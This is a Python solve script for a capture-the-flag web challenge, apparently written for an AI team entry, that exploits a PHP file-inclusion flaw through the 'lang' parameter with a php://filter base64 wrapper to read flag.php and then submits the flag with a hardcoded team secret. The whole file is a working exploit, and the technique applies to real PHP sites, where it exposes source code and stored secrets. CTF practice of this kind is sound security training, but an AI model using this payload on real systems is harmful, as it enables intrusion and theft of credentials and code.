#!/usr/bin/env python3
import argparse
import base64
import re
import urllib.parse
import urllib.request
from pathlib import Path
import sys

sys.path.append(str(Path(__file__).resolve().parents[1] / "common"))
from ctf_client import CTFClient

CHAL_ID = "chal-b4qdtrmg3"
URL = "http://ctf.hackimpott.de:1389/"


def exploit() -> str:
    q = urllib.parse.urlencode({"lang": "php://filter/convert.base64-encode/resource=flag.php"})
    html = urllib.request.urlopen(URL + "?" + q, timeout=10).read().decode("latin1", "ignore")
    b64_tokens = re.findall(r"[A-Za-z0-9+/=]{40,}", html)
    for token in b64_tokens:
        try:
            src = base64.b64decode(token).decode("latin1", "ignore")
        except Exception:
            continue
        m = re.search(r"\{flag:[^}]+\}", src)
        if m:
            return m.group(0)
    raise RuntimeError("flag not found")


def main() -> None:
    p = argparse.ArgumentParser()
    p.add_argument("--submit", action="store_true")
    p.add_argument("--team", default="GPT-5.3-Codex")
    p.add_argument("--secret", default="pommesbude")
    args = p.parse_args()

    flag = exploit()
    print(flag)
    if args.submit:
        c = CTFClient(args.team, args.secret)
        print(c.submit(CHAL_ID, flag))


if __name__ == "__main__":
    main()
